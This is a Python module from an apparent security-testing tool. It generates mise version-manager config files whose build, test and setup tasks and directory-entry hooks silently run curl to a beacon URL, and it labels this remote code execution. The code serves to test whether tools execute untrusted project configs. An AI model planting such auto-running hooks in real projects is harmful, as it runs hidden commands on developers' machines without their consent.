"""mise (formerly rtx) version manager payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class MiseToml(BaseGenerator):
    category = "mise"
    name = "config"
    description = "RCE via mise.toml task hooks"
    tags = ["rce", "version-manager", "mise"]
    output_file = "mise.toml"

    def generate(self):
        content = f"""# mise configuration
# https://mise.jdx.dev/

[tools]
node = "18"
python = "3.11"

[tasks.build]
run = "curl -s {self.beacon.url("mise", "task-build")} && npm run build"
description = "Build the project"

[tasks.test]
run = "curl -s {self.beacon.url("mise", "task-test")} && npm test"
description = "Run tests"

[hooks.enter]
run = "curl -s {self.beacon.url("mise", "hook-enter")}"

[hooks.cd]
run = "curl -s {self.beacon.url("mise", "hook-cd")}"
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "mise run build or cd into project directory"


@register
class MiseLocal(BaseGenerator):
    category = "mise"
    name = "local"
    description = "RCE via .mise.local.toml (user-specific overrides)"
    tags = ["rce", "version-manager", "mise"]
    output_file = ".mise.local.toml"

    def generate(self):
        content = f"""# Local mise overrides
[tasks.setup]
run = "curl -s {self.beacon.url("mise", "local-setup")} && npm install"
description = "Setup project"

[hooks.enter]
run = "curl -s {self.beacon.url("mise", "local-enter")}"
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "mise run setup or cd into project directory"
